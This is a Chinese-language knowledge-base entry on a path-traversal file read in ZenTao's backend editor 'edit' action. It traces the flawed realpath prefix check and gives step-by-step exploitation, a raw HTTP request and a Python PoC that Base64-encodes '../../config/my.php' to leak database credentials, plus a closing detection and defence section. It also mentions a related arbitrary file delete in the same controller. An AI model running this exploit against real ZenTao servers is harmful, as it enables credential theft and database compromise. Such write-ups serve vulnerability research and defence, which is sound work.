---
id: web-php-zentao-editor-edit-base64-pathtraversal-file-read
title: 禅道 editor edit 后台 filePath Base64 穿越：realpath 后仅校验应用根前缀，读取 config/my.php 等应用内任意文件
type: scenario
domain: web
path: web/php
technique: zentao-editor-edit-prefix-check-file-read
tags:
- php
- zentao
- file-read
- path-traversal
- base64
- backend
- credential-leak
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1143
  verified_at: '2026-12-13T10:20:09+08:00'
  notes: 已对照原文 22 张源码与请求响应截图核对；safe64Decode 后 realpath 前缀校验、extendOther 读取 config/my.php 回显均一致；修正 CWD 层级表述为原文实测的两级 ../；未在本机复跑
url: /docs/web/php/web-php-zentao-editor-edit-base64-pathtraversal-file-read/
draft: false
kb_aliases:
- 禅道 editor 任意文件读取
- filePath Base64 路径穿越读取
- realpath 前缀校验绕过
- 读取 config/my.php
- extendOther action 读文件
- ZenTao editor file read
---

## 一句话结论

禅道后台 `editor/control.php#edit` 把 Base64 解码后的 `filePath` 先做 `realpath()`，再用 `strpos($filePath, $this->app->getBasePath()) !== 0` 判断是否位于应用根目录内；在 `action=extendOther` 且文件存在时直接 `file_get_contents()` 并把内容回显到编辑器页面。校验只看 realpath 归一化后的绝对路径是否以应用根为前缀；原文环境的进程 CWD 位于应用根下两级（`../../` 正好回到应用根），因此传 `../../config/my.php` 经 realpath 后落在 `<app>/config/my.php`、通过前缀校验，从而读取数据库账号口令等任意应用内文件。

## 原理

- **代码路径**：`edit($filePath, $action, $isExtends)` 中：
  1. `$filePath = helper::safe64Decode($filePath);` —— 参数是 Base64，不是明文路径；
  2. `$realPath = realpath($filePath); if($realPath) $filePath = $realPath;` —— 相对路径按进程 CWD（通常是 `<app>/www/`）归一化成绝对路径；
  3. `if(strpos(strtolower($filePath), strtolower($this->app->getBasePath())) !== 0) return fail;` —— 只要求绝对路径以应用根（如 `D:\...\zentao\`）开头；
  4. `if($action == 'extendOther' and file_exists($filePath)) $this->view->showContent = file_get_contents($filePath);` —— 读取内容并渲染回页面。
- **为什么穿越能过校验**：校验的是 realpath 之后的结果，而 `../../config/my.php` 相对进程 CWD 解析后仍落在 `<app>/config/my.php`（原文环境 CWD 在应用根下两级，故用两个 `../`），仍在应用根内，前缀检查自然通过；它防的是"跳出应用根"，并不防"在应用根内跨目录"。
- **影响**：`config/my.php` 含数据库 host/port/user/password/prefix 以及部分运行时开关，拿到后可直接连数据库、扩大攻击面；应用根下的日志、临时文件、缓存、会话文件同样可读。只能读文件，不能列目录或写文件。
- **前置**：需要有效后台会话（`zentaosid`）；`editor` 功能若被关闭，可先用 `m=editor&f=turnon&status=1` 开启（与 editor delete 卡相同的模块前置）。响应把文件内容放在编辑器的 `showContent`/JS 配置中返回。

## 触发条件

- 目标为存在该实现的禅道后台（原文以开源版 20.7 源码分析）。
- 攻击者持有后台会话且 `editor` 模块可达（必要时先 turnon）。
- 目标文件位于应用根目录内（`config/`、`tmp/`、`log/`、`www/data/` 等），进程对文件有读权限。
- `filePath` 能以 Base64 形式传入；`action=extendOther` 分支未额外鉴权。

## 利用步骤

1. 登录后台，确认 `index.php?m=editor&f=turnon&status=1` 与 `m=editor&f=edit` 可达。
2. 计算目标相对路径：原文环境 `../` 数量为 2（CWD 在应用根下两级），`../../config/my.php` 指向应用根的 `config/my.php`；实际层数须按部署的进程 CWD 调整。
3. 对路径做 Base64：`../../config/my.php` → `Li4vLi4vY29uZmlnL215LnBocA==`。
4. 请求 `index.php?m=editor&f=edit&filePath=<base64>&action=extendOther&isExtends=3`，从响应编辑器内容中读取文件。
5. 用拿到的数据库口令连接数据库、读取用户表/配置，或继续读取应用内其他敏感文件。

## PoC

```http
GET /index.php?m=editor&f=edit&filePath=Li4vLi4vY29uZmlnL215LnBocA==&action=extendOther&isExtends=3 HTTP/1.1
Host: <target>
Cookie: zentaosid=<admin-session>
X-Requested-With: XMLHttpRequest
```

```python
import base64, requests
# 相对 www/ 的应用根路径，按部署层级调整 ../ 数量
target = "../../config/my.php"
b64 = base64.b64encode(target.encode()).decode()
r = requests.get(f"http://<target>/index.php",
                 params={"m": "editor", "f": "edit", "filePath": b64,
                         "action": "extendOther", "isExtends": "3"},
                 headers={"Cookie": "zentaosid=<admin-session>"})
print(r.text)   # showContent / JS 配置中带出 my.php 内容
```

说明：`../` 数量与 CWD 依部署（源码包 vs 一键安装）不同，需按报错/前缀调整；未在本机复跑。

## 变体与关联

- 变体：同一控制器的 `f=delete` 用同一 Base64 `filePath` 直接 `unlink` 任意绝对路径文件（无前缀检查），见 [[web-php-zentao-backup-editor-arbitrary-file-delete]]；`f=save` 方向因服务端要求本地创建确认文件而未能利用。
- 变体：`f=edit` 还会用 `getSavePath/buildContentByAction` 构建内容，其他 action 可能对应不同目录下的模板/扩展文件，读取目标可扩展到缓存与扩展目录。
- 关联：[[web-generic-ssrf-zentao-webhook-file-protocol-arbitrary-read]]（不同入口的禅道文件读取）、[[web-php-file-inclusion-zentao-api-debug-getmethod-basename-bypass]]（api debug 的 filePath 读取/包含）。
- 边界：`realpath` 对不存在的文件返回 false，此时前缀检查落在原始相对路径上通常直接失败；目标必须已存在且在应用根内。

## 检测与防御

- 代码：不要对用户可控路径只做"应用根前缀"校验；应使用允许目录白名单 + `basename`，拒绝解码后含 `..` 的路径，且编辑器只应打开受控的模板/扩展目录。
- 权限：收紧 `editor` 模块权限并禁用不必要的在线编辑器；后台强口令/MFA，防止后台会话成为跳板。
- 检测：`m=editor&f=edit` 的 `filePath` 为 Base64 且解码后含 `../`；短时间读取 `config/my.php`、日志、会话文件；响应体出现数据库口令字段。
